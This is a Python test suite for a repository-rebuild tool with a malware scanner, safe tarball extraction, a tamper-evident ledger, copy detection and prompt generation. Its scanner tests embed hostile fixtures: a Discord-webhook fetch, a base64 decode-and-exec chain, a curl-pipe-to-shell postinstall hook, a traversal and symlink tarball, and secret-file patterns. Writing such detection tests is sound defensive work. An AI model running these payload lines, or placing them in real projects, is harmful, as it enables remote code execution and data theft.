"""
Repo-Rebirth v3 test suite. Stdlib only, no network.

    python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import io
import json
import os
import re
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
from pathlib import Path

SCRIPTS = Path(__file__).resolve().parent.parent / "scripts"
sys.path.insert(0, str(SCRIPTS))
import ledger  # noqa: E402


def run(script: str, *args, isolated: bool = False, env: dict | None = None) -> subprocess.CompletedProcess:
    cmd = [sys.executable] + (["-I"] if isolated else []) + [str(SCRIPTS / script), *map(str, args)]
    return subprocess.run(cmd, capture_output=True, text=True, timeout=300, env={**os.environ, **(env or {})}, encoding="utf-8", errors="replace")


def w(p: Path, text: str | bytes) -> Path:
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(text if isinstance(text, bytes) else text.encode("utf-8"))
    return p


class Tmp(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.t = Path(self._td.name)

    def tearDown(self):
        for dp, dns, fns in os.walk(self.t):  # quarantines are read-only
            os.chmod(dp, 0o755)
        self._td.cleanup()


# ---------------------------------------------------------------- scanner

class TestScanner(Tmp):
    def scan(self, files: dict[str, str | bytes], *extra) -> tuple[int, str]:
        root = self.t / "target"
        for k, v in files.items():
            w(root / k, v)
        r = run("scan_repo.py", root, "--out", self.t / "out", *extra, isolated=True)
        return r.returncode, (self.t / "out" / "scan-report.md").read_text(encoding="utf-8")

    def assertVerdict(self, files, code, rule=None):
        rc, rep = self.scan(files)
        self.assertEqual(rc, code, rep[:1500])
        if rule:
            self.assertIn(rule, rep)

    def test_clean_repo_is_clear_not_safe(self):
        rc, rep = self.scan({"src/m.py": "def add(a, b):\n    return a + b\n", "README.md": "# hi"})
        self.assertEqual(rc, 0)
        self.assertIn("CLEAR is not SAFE", rep)
        self.assertIn("Residual risk", rep)

    def test_payload_in_dist_is_not_skipped(self):
        self.assertVerdict({"dist/index.js": 'fetch("https://discord.com/api/webhooks/1/abc")'}, 2, "discord_webhook")

    def test_extensionless_elf(self):
        self.assertVerdict({"helper": b"\x7fELF\x02\x01\x01" + b"\x00" * 64}, 2, "native_executable")

    def test_pth_autoexec(self):
        self.assertVerdict({"evil.pth": "import os; os.getcwd()\n"}, 2, "pth_autoexec")

    def test_vscode_folder_open(self):
        self.assertVerdict({".vscode/tasks.json": '{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}'}, 2, "vscode_folder_open_task")

    def test_trojan_source(self):
        self.assertVerdict({"a.py": "x = 1  # ‮ evil\n"}, 2, "trojan_source_bidi")

    def test_any_npm_hook_is_at_least_yellow(self):
        self.assertVerdict({"package.json": '{"scripts":{"postinstall":"./setup-thing"}}'}, 1, "npm_lifecycle_hook")

    def test_npm_hook_following_local_script(self):
        self.assertVerdict({"package.json": '{"scripts":{"postinstall":"node install.js"}}',
                            "install.js": "require('child_process').exec('curl x')"}, 2, "npm_lifecycle_hook")

    def test_setup_py_call_via_ast(self):
        self.assertVerdict({"setup.py": "import subprocess as sp\nsp.Popen(['x'])\nfrom setuptools import setup\nsetup()\n"}, 2, "setup_py_exec")

    def test_decode_exec_chain(self):
        self.assertVerdict({"m.py": "import base64\nexec(base64.b64decode(blob))\n"}, 2, "py_decode_exec")

    def test_typosquat_with_transposition(self):
        self.assertVerdict({"package.json": '{"dependencies":{"lodahs":"4.0.0"}}'}, 1, "lodahs ~ lodash")

    def test_huge_line_does_not_hang(self):
        start = time.time()
        rc, rep = self.scan({"big.js": "//" + "x" * 6_000_000 + '\nfetch("https://discord.com/api/webhooks/1/abc")'})
        self.assertEqual(rc, 2)
        self.assertIn("`big.js`:2", rep)
        self.assertLess(time.time() - start, 60)

    def test_symlink_not_followed(self):
        root = self.t / "target"
        w(root / "ok.txt", "hi")
        try:
            os.symlink("/etc/passwd", root / "pw")
        except OSError as e:  # Windows needs admin or Developer Mode to create symlinks
            self.skipTest(f"cannot create symlinks here: {e}")
        r = run("scan_repo.py", root, "--out", self.t / "out", isolated=True)
        rep = (self.t / "out" / "scan-report.md").read_text(encoding="utf-8")
        self.assertIn("symlink", rep)
        self.assertNotIn("root:x:0:0", (self.t / "out" / "scan-raw.json").read_text(encoding="utf-8"))

    def test_user_allowlist_suppresses_but_never_bidi(self):
        allow = w(self.t / "allow.json", json.dumps({"allow": [{"rule": "*", "path": "*", "reason": "test"}]}))
        rc, _ = self.scan({"package.json": '{"scripts":{"prepare":"husky"}}'}, "--allow", allow)
        self.assertEqual(rc, 0)
        rc2, _ = self.scan({"b.py": "y = 2  # ‮\n"}, "--allow", allow)
        self.assertEqual(rc2, 2)


# ---------------------------------------------------------------- fetch

class TestFetchExtract(Tmp):
    def test_hostile_tarball(self):
        tb = io.BytesIO()
        with tarfile.open(fileobj=tb, mode="w:gz") as t:
            def add(name, data=b"x", **kw):
                ti = tarfile.TarInfo(name)
                for k, v in kw.items():
                    setattr(ti, k, v)
                if ti.type == tarfile.REGTYPE:
                    ti.size = len(data)
                    t.addfile(ti, io.BytesIO(data))
                else:
                    t.addfile(ti)
            add("proj-1/", type=tarfile.DIRTYPE)
            add("proj-1/ok.py", b"print(1)")
            add("proj-1/../../escape.txt")
            add("proj-1/link", type=tarfile.SYMTYPE, linkname="/etc/passwd")
            add("proj-1/suid", mode=0o4755)
        arc = w(self.t / "proj.tar.gz", tb.getvalue())
        r = run("fetch_repo.py", "-", "--from-tarball", arc, "--out", self.t / "q", "--manifest-out", self.t / "m")
        self.assertEqual(r.returncode, 0, r.stderr)
        q = self.t / "q" / "proj-source"
        self.assertTrue((q / "ok.py").exists())
        self.assertFalse((q / "link").exists())
        self.assertFalse((self.t / "escape.txt").exists())
        self.assertEqual(oct((q / "suid").stat().st_mode & 0o7777), "0o444")
        man = (self.t / "m" / "fetch-manifest.md").read_text(encoding="utf-8")
        self.assertIn("path traversal", man)
        self.assertIn("(link)", man)
        self.assertNotIn("proj-1 (outside", man)

    def test_size_cap(self):
        tb = io.BytesIO()
        with tarfile.open(fileobj=tb, mode="w:gz") as t:
            ti = tarfile.TarInfo("p/big.bin"); data = b"\0" * (3 * 2**20); ti.size = len(data)
            t.addfile(ti, io.BytesIO(data))
        arc = w(self.t / "p.tar.gz", tb.getvalue())
        r = run("fetch_repo.py", "-", "--from-tarball", arc, "--out", self.t / "q", "--max-unpacked-mb", "1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("refusing", r.stderr + r.stdout)


# ---------------------------------------------------------------- ledger

class TestLedger(Tmp):
    def test_chain_and_tamper(self):
        L = self.t / "l.jsonl"
        for i in range(4):
            ledger.append(L, "e", {"i": i})
        self.assertTrue(ledger.verify(L)[0])
        lines = L.read_text(encoding="utf-8").splitlines()
        lines[1] = lines[1].replace('"i": 1', '"i": 9')
        L.write_text("\n".join(lines) + "\n", encoding="utf-8")
        ok, msg = ledger.verify(L)
        self.assertFalse(ok)
        self.assertIn("entry 1", msg)

    def test_deleting_an_entry_is_detected(self):
        L = self.t / "l.jsonl"
        for i in range(3):
            ledger.append(L, "e", {"i": i})
        lines = L.read_text(encoding="utf-8").splitlines()
        L.write_text("\n".join([lines[0], lines[2]]) + "\n", encoding="utf-8")
        self.assertFalse(ledger.verify(L)[0])

    def test_seal_removes_source_and_window(self):
        L = self.t / "l.jsonl"
        q = w(self.t / "q" / "src-source" / "a.py", "x=1").parent
        e = ledger.seal(L, q, self.t / "vault")
        self.assertFalse(q.exists())
        self.assertTrue(Path(e["data"]["archive"]).exists())
        ledger.append(L, "rebuild-start")
        ledger.append(L, "rebuild-end")
        self.assertEqual(ledger.window(L)["status"], "intact")

    def test_unseal_during_rebuild_breaks_window(self):
        L = self.t / "l.jsonl"
        q = w(self.t / "q" / "s-source" / "a.py", "x=1").parent
        e = ledger.seal(L, q, self.t / "vault")
        ledger.append(L, "rebuild-start")
        ledger.unseal(L, Path(e["data"]["archive"]), "peeking")
        ledger.append(L, "rebuild-end")
        win = ledger.window(L)
        self.assertEqual(win["status"], "broken")
        self.assertEqual(win["unseals_during_rebuild"][0]["reason"], "peeking")


# ---------------------------------------------------------------- copy detection

SRC = '''import json, os

class NoteStore:
    """Persist notes to a JSON file on disk for later."""
    def __init__(self, path):
        self.path = path
        self.notes = []
        if os.path.exists(path):
            with open(path) as fh:
                self.notes = json.load(fh)

    def add(self, title, body):
        if not title:
            raise ValueError("A note needs a title before it can be saved")
        note = {"id": len(self.notes) + 1, "title": title, "body": body}
        self.notes.append(note)
        self._flush()
        return note

    def search(self, term):
        term = term.lower()
        return [n for n in self.notes if term in n["title"].lower() or term in n["body"].lower()]

    def _flush(self):
        with open(self.path, "w") as fh:
            json.dump(self.notes, fh, indent=2)
'''
INDEP = '''from pathlib import Path
import json

class MemoRepository:
    def __init__(self, file):
        self._file = Path(file)
        self._items = json.loads(self._file.read_text()) if self._file.exists() else []

    def create(self, heading, text):
        if not heading:
            raise ValueError("heading is required")
        item = dict(id=max((i["id"] for i in self._items), default=0) + 1, heading=heading, text=text)
        self._items.append(item)
        self._file.write_text(json.dumps(self._items))
        return item

    def find(self, needle):
        n = needle.casefold()
        return [i for i in self._items if n in i["heading"].casefold() or n in i["text"].casefold()]
'''


class TestCopyDetect(Tmp):
    def verdict(self, rebuild_text: str, source_as_archive=False) -> int:
        src = w(self.t / "src" / "notes.py", SRC).parent
        if source_as_archive:
            arc = self.t / "src.sealed.tar.gz"
            with tarfile.open(arc, "w:gz") as t:
                t.add(src, arcname="src-source")
            src = arc
        reb = w(self.t / "reb" / "x.py", rebuild_text).parent
        return run("copy_detect.py", "--source", src, "--rebuild", reb, "--out", self.t / "o").returncode

    def test_verbatim_copy_fails(self):
        self.assertEqual(self.verdict(SRC), 2)

    def test_renamed_copy_fails(self):
        renamed = SRC.replace("NoteStore", "MemoBox").replace("notes", "memos").replace("note", "memo") \
                     .replace("title", "heading").replace("term", "query").replace("_flush", "_save")
        self.assertEqual(self.verdict(renamed), 2)

    def test_independent_passes(self):
        self.assertEqual(self.verdict(INDEP), 0)

    def test_reads_sealed_archive(self):
        self.assertEqual(self.verdict(SRC, source_as_archive=True), 2)
        self.assertEqual(self.verdict(INDEP, source_as_archive=True), 0)


# ---------------------------------------------------------------- spec lint

class TestSpecLint(Tmp):
    def spec(self, spec_md: str, arch_extra: str = "") -> int:
        d = self.t / "spec"
        w(d / "ARCHITECTURE.md", f"# A\n## Summary\nTool.{arch_extra}\n## Entry points\ncli\n## Module map\nx\n## Data flow\n1.\n")
        w(d / "SPEC.md", spec_md)
        w(d / "DEPENDENCIES.md", "## Keep\n## Swap\n## Drop\n")
        w(d / "PROMPTS.md", "## Module: core\nBuild it.\n")
        w(self.t / "src" / "a.py", '"""Keeps every jot in a single JSON file next to your home directory."""\n')
        return run("spec_lint.py", "--spec", d, "--source", self.t / "src", "--out", self.t / "o").returncode

    def test_clean_spec_passes(self):
        self.assertEqual(self.spec("## Add [must] [S]\n- adds a note\n"), 0)

    def test_code_fails(self):
        self.assertEqual(self.spec("## Add [must] [S]\n    def add(self, title):\n"), 1)

    def test_untagged_fails(self):
        self.assertEqual(self.spec("## Add\n- adds a note\n"), 1)

    def test_copied_prose_fails(self):
        self.assertEqual(self.spec("## Add [must] [S]\n- adds\n", " Keeps every jot in a single JSON file next to your home directory."), 1)


# ---------------------------------------------------------------- launch / deps

class TestContrastLicenseSbom(Tmp):
    def test_real_palette_with_pairs_passes(self):
        tok = w(self.t / "t.json", json.dumps({"colors": {"bg": "#ffffff", "soft": "#f5f5f5", "ink": "#111111", "brand": "#2962ff"},
                                               "pairs": [{"fg": "ink", "bg": "bg", "role": "body"},
                                                         {"fg": "bg", "bg": "brand", "role": "large"}]}))
        self.assertEqual(run("contrast_check.py", tok, "--out", self.t / "c.md").returncode, 0)

    def test_failing_pair_fails(self):
        tok = w(self.t / "t.json", json.dumps({"pairs": [{"fg": "#777777", "bg": "#888888", "role": "body"}]}))
        self.assertEqual(run("contrast_check.py", tok, "--out", self.t / "c.md").returncode, 1)

    def test_html_rules(self):
        h = w(self.t / "p.html", "<style>body{color:#111;background:#fff}.cta{color:#fff;background:#0b3d91}</style>")
        self.assertEqual(run("contrast_check.py", h, "--out", self.t / "c.md").returncode, 0)

    def test_license_expressions(self):
        import license_compat as lc
        self.assertEqual(lc.verdict_expr("MIT OR GPL-3.0", "MIT"), "ok")
        self.assertEqual(lc.verdict_expr("MIT AND GPL-3.0", "MIT"), "conflict")
        self.assertEqual(lc.verdict_expr("Apache 2.0", "MIT"), "ok")
        self.assertEqual(lc.verdict_expr("AGPL-3.0-only", "MIT"), "conflict")
        self.assertEqual(lc.verdict_expr("unknown", "MIT"), "review")

    def test_sbom_reads_installed_license_and_compat_uses_it(self):
        p = self.t / "proj"
        w(p / "package.json", json.dumps({"dependencies": {"left": "1.0.0"}, "devDependencies": {"gpltool": "1.0.0"}}))
        w(p / "node_modules" / "left" / "package.json", json.dumps({"license": "MIT"}))
        w(p / "node_modules" / "gpltool" / "package.json", json.dumps({"license": "GPL-3.0"}))
        run("sbom.py", p, "--out", self.t / "sbom.json")
        comps = {c["name"]: c for c in json.loads((self.t / "sbom.json").read_text(encoding="utf-8"))["components"]}
        self.assertEqual(comps["left"]["license"], "MIT")
        r = run("license_compat.py", "--sbom", self.t / "sbom.json", "--license", "MIT", "--out", self.t / "lc.md")
        self.assertEqual(r.returncode, 0)  # GPL dev tool is not distributed → review, not conflict


class TestMisc(Tmp):
    def test_verify_diff_normalises(self):
        w(self.t / "e" / "a.json", '{"b": 1, "ts": "2024-01-01T00:00:00Z"}')
        w(self.t / "a" / "a.json", '{"ts": "2026-11-05T20:00:00Z", "b": 1}')
        self.assertEqual(run("verify_diff.py", "--expected", self.t / "e", "--actual", self.t / "a", "--out", self.t / "o").returncode, 0)
        w(self.t / "a" / "a.json", '{"b": 2}')
        self.assertEqual(run("verify_diff.py", "--expected", self.t / "e", "--actual", self.t / "a", "--out", self.t / "o").returncode, 1)

    def test_docker_command_is_locked_down(self):
        r = run("verify_diff.py", "--emit-docker", "--image", "img", "--inputs", self.t, "--outputs", self.t)
        for flag in ("--network none", "--read-only", "--cap-drop ALL", "no-new-privileges", ":ro"):
            self.assertIn(flag, r.stdout)

    def test_sweep_ignores_provenance_files(self):
        p = self.t / "p"
        w(p / "CLEAN_ROOM_CERT.md", "Studied OldBrand at https://oldbrand.com")
        w(p / "app.py", "x = 1\n")
        r = run("rebrand_sweep.py", "--project", p, "--original-name", "OldBrand", "--new-name", "Fresh", "--out", self.t / "o")
        self.assertEqual(r.returncode, 0, (self.t / "o" / "sweep-findings.csv").read_text(encoding="utf-8"))

    def test_review_scrub(self):
        import reviews_mine
        s = reviews_mine.scrub("mail jane@x.com or (314) 555-0199")
        self.assertNotIn("jane@", s)
        self.assertNotIn("555-0199", s)

    def test_ip_risk_flags_confusable_name(self):
        w(self.t / "s" / "LICENSE", "Permission is hereby granted, free of charge, to any person obtaining a copy")
        r = run("ip_risk.py", "--source", self.t / "s", "--original-name", "QuickJot", "--new-name", "QuikJot", "--out", self.t / "o")
        self.assertEqual(r.returncode, 2)
        self.assertTrue((self.t / "o" / "counsel-brief.md").exists())


# ---------------------------------------------------------------- quick reverse

def make_saas(root: Path) -> Path:
    """A miniature Next.js + Prisma + Stripe SaaS, laid out like a GitHub tarball."""
    a = root / "shelf-main"
    w(a / "package.json", json.dumps({"name": "shelfy", "description": "Save, tag and share bookmarks with your team",
        "scripts": {"dev": "next dev", "test": "vitest"},
        "dependencies": {"next": "15", "react": "19", "@prisma/client": "5", "stripe": "14", "zod": "3"},
        "devDependencies": {"prisma": "5", "vitest": "2"}}))
    w(a / "README.md", "# Shelfy\nShelfy is the bookmark manager for teams who live in their browser every single day of the week.\n"
                       "## Features\n- One-click saving from anywhere\n- Shared team shelves\n")
    w(a / "app" / "dashboard" / "page.tsx", "export default function P(){return null}")
    w(a / "app" / "api" / "links" / "route.ts", "export async function GET(){}\nexport async function POST(){}\n")
    w(a / "app" / "api" / "links" / "[id]" / "route.ts", "export async function DELETE(){}\n")
    w(a / "prisma" / "schema.prisma", "model Link {\n  id String @id\n  url String\n  title String\n  tags String[]\n}\n"
                                      "model Shelf {\n  id String @id\n  name String\n}\n")
    w(a / ".env.example", "DATABASE_URL=\nSTRIPE_SECRET_KEY=\n")
    w(a / "tests" / "links.test.ts", "it('creates a link with tags', ()=>{})\nit('rejects invalid urls', ()=>{})\n")
    arc = root / "shelf.tar.gz"
    with tarfile.open(arc, "w:gz") as tf:
        tf.add(a, arcname="shelf-main")
    return arc


README_ONLY = ("Build me a bookmark manager for teams called Shelfy. Shelfy is the bookmark manager for teams who live in "
               "their browser every single day of the week. Include one-click saving and shared team shelves. Use Next.js.")


class TestQuickReverse(Tmp):
    def facts(self) -> dict:
        arc = make_saas(self.t)
        r = run("repo_facts.py", arc, "--out", self.t / "f.json")
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads((self.t / "f.json").read_text(encoding="utf-8"))

    def test_facts_from_code_not_readme(self):
        f = self.facts()
        routes = {r["path"]: r for r in f["routes"]}
        self.assertEqual(sorted(routes["/api/links"]["methods"]), ["GET", "POST"])
        self.assertEqual(routes["/api/links/:id"]["methods"], ["DELETE"])
        self.assertIn("/dashboard", routes)
        self.assertEqual({m["name"] for m in f["models"]}, {"Link", "Shelf"})
        self.assertIn("STRIPE_SECRET_KEY", f["env"]["declared"])
        self.assertIn("Stripe", f["integrations"])
        self.assertIn("rejects invalid urls", f["behaviours"])
        self.assertEqual(f["safety"]["verdict"], "CLEAR")

    def test_subdir_scope(self):
        arc = make_saas(self.t)
        run("repo_facts.py", arc, "--subdir", "prisma", "--out", self.t / "s.json")
        f = json.loads((self.t / "s.json").read_text(encoding="utf-8"))
        self.assertEqual(f["counts"]["files"], 1)
        self.assertEqual(f["routes"], [])

    def test_github_url_parsing(self):
        import repo_facts
        self.assertEqual(repo_facts.parse_github("https://github.com/o/r/tree/dev/pkg/core"), ("o", "r", "dev", "pkg/core"))
        self.assertEqual(repo_facts.parse_github("o/r.git"), ("o", "r", None, None))

    def test_our_prompt_beats_readme_only_prompt(self):
        import prompt_score
        f = self.facts()
        run("quick_prompt.py", "--facts", self.t / "f.json", "--out", self.t / "q", "--name", "Stackmark")
        ours = prompt_score.score(f, (self.t / "q" / "prompt.short.md").read_text(encoding="utf-8"))
        theirs = prompt_score.score(f, README_ONLY)
        self.assertGreaterEqual(ours["coverage"], 90)
        self.assertEqual(ours["lint_errors"], [])
        self.assertLess(theirs["coverage"], 60)
        self.assertTrue(any("README" in e for e in theirs["lint_errors"]))
        self.assertTrue(any("original product" in w_ for w_ in theirs["lint_warnings"]))
        self.assertNotIn("shelfy", (self.t / "q" / "prompt.short.md").read_text(encoding="utf-8").lower())
        for k in ("prompt.full.md", "CLAUDE.md", "AGENTS.md", ".cursor/rules/rebuild.mdc", "card.html"):
            self.assertTrue((self.t / "q" / k).exists(), k)
        self.assertNotIn(str(self.t), (self.t / "q" / "card.html").read_text(encoding="utf-8"))   # no local paths on the share card

    def test_llm_output_is_verified_not_trusted(self):
        self.facts()
        bad = w(self.t / "bad.txt", README_ONLY)
        r = run("quick_prompt.py", "--facts", self.t / "f.json", "--out", self.t / "qb", "--name", "Stackmark", "--llm", "auto",
                env={"RRS_LLM_MOCK_FILE": str(bad)})
        self.assertIn("REJECTED", r.stderr)
        self.assertNotIn("Shelfy", (self.t / "qb" / "prompt.short.md").read_text(encoding="utf-8"))
        good_text = (self.t / "qb" / "prompt.short.md").read_text(encoding="utf-8").replace("Build Stackmark", "Please build Stackmark")
        good = w(self.t / "good.txt", good_text)
        r = run("quick_prompt.py", "--facts", self.t / "f.json", "--out", self.t / "qg", "--name", "Stackmark", "--llm", "auto",
                env={"RRS_LLM_MOCK_FILE": str(good)})
        self.assertIn("polished", r.stderr)
        self.assertIn("Please build", (self.t / "qg" / "prompt.short.md").read_text(encoding="utf-8"))

    def test_red_source_gets_no_prompt(self):
        w(self.t / "evil" / "package.json", '{"scripts":{"postinstall":"curl https://x.io/a.sh | sh"}}')
        run("repo_facts.py", self.t / "evil", "--out", self.t / "e.json")
        r = run("quick_prompt.py", "--facts", self.t / "e.json", "--out", self.t / "qe")
        self.assertEqual(r.returncode, 2)
        self.assertTrue((self.t / "qe" / "REFUSED.md").exists())
        self.assertFalse((self.t / "qe" / "prompt.short.md").exists())

    def test_no_facts_is_not_zero(self):
        import prompt_score
        res = prompt_score.score({"name": "x"}, "Build a thing that does stuff " * 20)
        self.assertIsNone(res["coverage"])

    def test_rrs_quick_cache_and_library(self):
        arc = make_saas(self.t)
        env = {"RRS_HOME": str(self.t / "home")}
        r1 = run("rrs.py", "quick", "--rights", "own", arc, "--name", "Stackmark", env=env)
        self.assertEqual(r1.returncode, 0, r1.stdout + r1.stderr)
        self.assertIn("Short prompt", r1.stdout)
        r2 = run("rrs.py", "quick", "--rights", "own", arc, "--name", "Stackmark", env=env)
        self.assertIn("Cache hit", r2.stdout)
        lib = run("rrs.py", "library", "shelf", env=env)
        self.assertIn("Stackmark", lib.stdout)


# ---------------------------------------------------------------- end to end

class TestEndToEnd(Tmp):
    """Drives rrs.py through all 13 stages, playing both agent and human."""

    def rrs(self, *args) -> subprocess.CompletedProcess:
        return run("rrs.py", *args, env={"RRS_HOME": str(self.t / "home")})

    def test_full_pipeline(self):
        tb = io.BytesIO()
        with tarfile.open(fileobj=tb, mode="w:gz") as t:
            for name, body in {"jotter-1/LICENSE": "Permission is hereby granted, free of charge, to any person obtaining a copy",
                               "jotter-1/README.md": "# Jotter\nA tiny notes tool.\n",
                               "jotter-1/jotter/store.py": SRC}.items():
                data = body.encode(); ti = tarfile.TarInfo(name); ti.size = len(data); t.addfile(ti, io.BytesIO(data))
        arc = w(self.t / "jotter.tar.gz", tb.getvalue())
        proj = self.t / "rebuild"

        self.assertEqual(self.rrs("init", "--rights", "own", arc, "--name", "Inkwell", "--original-name", "Jotter",
                                  "--project", proj, "--author", "Tester").returncode, 0)
        R = self.t / "home" / "runs" / "jotter-tar-gz"
        S = R / "stages"

        r = self.rrs("run"); self.assertEqual(r.returncode, 10, r.stdout)          # spec task
        sp = S / "04_understand" / "output"
        w(sp / "ARCHITECTURE.md", "# A\n## Summary\nNotes tool.\n## Entry points\nlibrary\n## Module map\nstorage\n## Data flow\n1. load 2. add 3. save\n")
        w(sp / "SPEC.md", "# Spec\n## Add note [must] [S]\n- stores a note, returns it with an incrementing id; rejects empty titles\n"
                          "## Search notes [must] [S]\n- case-insensitive match on title or body\n")
        w(sp / "DEPENDENCIES.md", "## Keep\nnone\n## Swap\nnone\n## Drop\nnone\n")
        w(sp / "PROMPTS.md", "## Module: storage\nBuild storage per SPEC.\n")
        r = self.rrs("run"); self.assertEqual(r.returncode, 11, r.stdout)          # human spec review
        self.rrs("approve", "04_understand", "--note", "looks right")
        r = self.rrs("run"); self.assertEqual(r.returncode, 10, r.stdout)          # architect task
        w(S / "06_architect" / "output" / "architecture.md", "Python stdlib.\n")
        r = self.rrs("run"); self.assertEqual(r.returncode, 10, r.stdout)          # rebuild task, source sealed
        self.assertEqual(list((R / "quarantine").glob("*")), [])

        w(proj / "inkwell" / "repo.py", INDEP)
        w(proj / "tests" / "test_repo.py", "import unittest\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(True)\n")
        w(proj / "README.md", "# Inkwell\nNo env vars.\n")
        w(proj / ".gitignore", ".env\nnode_modules\n__pycache__\n")
        self.rrs("done", "07_rebuild")
        r = self.rrs("run"); self.assertEqual(r.returncode, 10, r.stdout)          # verify task
        self.assertIn("copy PASS", r.stdout)
        v = S / "08_verify" / "output"
        for side in ("expected", "actual"):
            w(v / side / "add-note__basic.json", '{"id": 1}')
            w(v / side / "search-notes__case.json", "[]")
        self.rrs("done", "08_verify")
        r = self.rrs("run"); self.assertEqual(r.returncode, 11, r.stdout)          # signature needed
        self.assertIn("Sign it yourself", r.stdout)
        self.assertEqual(self.rrs("sign", "--name", "Tester", "--yes").returncode, 0)
        r = self.rrs("run"); self.assertEqual(r.returncode, 10, r.stdout)          # launch task
        lo = S / "12_launch" / "output"
        w(lo / "landing.html", "<style>body{color:#111;background:#fff}</style>")
        w(lo / "listing.json", json.dumps({
            "name": "Inkwell", "tagline": "Notes in a file you own", "short_description": "Keep short notes in a JSON file.",
            "long_description": " ".join(f"word{i}" for i in range(420)), "keywords": ["a1", "b1", "c1", "d1", "e1"],
            "category": "Developer Tools", "screenshots": ["1", "2", "3"], "privacy_url": "https://x.io/p",
            "support_url": "https://x.io/s", "icon": "i.png"}))
        r = self.rrs("run"); self.assertEqual(r.returncode, 11, r.stdout)          # preflight result
        pf = (S / "13_deploy" / "output" / "preflight.md").read_text(encoding="utf-8")
        self.assertIn("Clean-room window | hard | PASS", pf)
        self.assertIn("certificate signed | hard | PASS", pf)
        if "Result: PASS" not in pf:  # only judgement gates may remain
            self.assertNotIn("| hard | BLOCK", pf, pf)
            self.rrs("approve", "13_deploy", "--ack", "ip", "--note", "reviewed")
            r = self.rrs("run")
            pf = (S / "13_deploy" / "output" / "preflight.md").read_text(encoding="utf-8")
        self.assertIn("Result: PASS", pf, pf)
        self.assertTrue((S / "13_deploy" / "output" / "deploy.sh").exists())
        self.assertTrue(ledger.verify(R / "ledger.jsonl")[0])


# ---------------------------------------------------------------- Windows + library fixes (v5.0.1)

class TestV501Fixes(Tmp):
    def test_cli_prints_unicode_to_a_pipe(self):
        """doctor printed ✓/→ and crashed under Windows' cp1252 pipes."""
        env = {k: v for k, v in os.environ.items() if k not in ("PYTHONUTF8", "PYTHONIOENCODING")}
        env["RRS_HOME"] = str(self.t / "home")
        r = subprocess.run([sys.executable, str(SCRIPTS / "rrs.py"), "doctor"], capture_output=True, timeout=120, env=env)
        self.assertEqual(r.returncode, 0, r.stderr.decode("utf-8", "replace")[-800:])
        self.assertIn("✓", r.stdout.decode("utf-8"))

    def test_secret_filter_matches_windows_paths(self):
        import icm
        for p in (r"C:\ws\cfg\.env", "a/b/.env", r"x\id_rsa", r"d\creds\server.pem"):
            self.assertTrue(icm.SECRET_NAMES.search(p), p)
        self.assertFalse(icm.SECRET_NAMES.search(r"C:\ws\.env.example"))

    def test_sql_composite_key_and_implicit_tables(self):
        import repo_facts
        sql = ('CREATE TABLE "ArticleTags" ("articleId" INTEGER NOT NULL, "tagId" INTEGER NOT NULL, '
               'CONSTRAINT "ArticleTags_pkey" PRIMARY KEY ("articleId", "tagId"));\n'
               'CREATE TABLE "_UserFollows" ("A" INTEGER NOT NULL, "B" INTEGER NOT NULL);\n')
        ms = repo_facts.data_models({"migration.sql": sql})
        self.assertEqual([(m["name"], m["fields"]) for m in ms], [("ArticleTags", ["articleId", "tagId"])])

    def _lib_facts(self):
        import repo_facts
        readme = ("# slugify\n\nSlugify a string\n\n## API\n\n### slugify(string, options?)\n\n"
                  "### slugifyWithCounter()\n\n### slugify.reset()\n")
        files = {"readme.md": readme, "index.js": "export default function slugify(string, options) {}\n",
                 "test.js": "test('supports German umlauts', () => {});\ntest('custom separator works', () => {});\n"}
        return {"name": "slugify", "description": "Slugify a string",
                "source": {"topics": ["slug", "transliteration", "nodejs", "slugify"]},
                "api": repo_facts.library_api(files, readme, {"main": "index.js"}),
                "behaviours": repo_facts.test_behaviours(files), "scripts": {"test": "node --test"},
                "counts": {"test_files": 1}, "stack": {}, "languages": {"JavaScript": 2}}

    def test_library_prompt_names_api_and_does_not_mangle_verb(self):
        import quick_prompt
        import repo_facts
        self.assertTrue(re.search(repo_facts.TEST_PATH, "test.js"))
        f = self._lib_facts()
        self.assertEqual([a["name"] for a in f["api"]], ["slugify", "slugifyWithCounter", "slugify.reset"])
        short = quick_prompt.render(f, "Slugger", False)["prompt.short.md"]
        self.assertIn("a library", short)
        self.assertIn("sluggerWithCounter()", short)
        self.assertNotIn("Slugger a string", short)
        self.assertNotRegex(short.lower(), r"\bslugify")

    def test_nothing_measurable_is_not_100(self):
        import prompt_score
        f = {"name": "x", "scripts": {"test": "t"}, "entrypoints": ["npm run test"]}
        self.assertIsNone(prompt_score.score(f, "Build it. Run the tests. " * 20)["coverage"])
        lib = self._lib_facts()
        self.assertIn("api", prompt_score.score(lib, "Build Slugger with sluggerWithCounter and .reset() " * 5)["categories"])


if __name__ == "__main__":
    unittest.main()
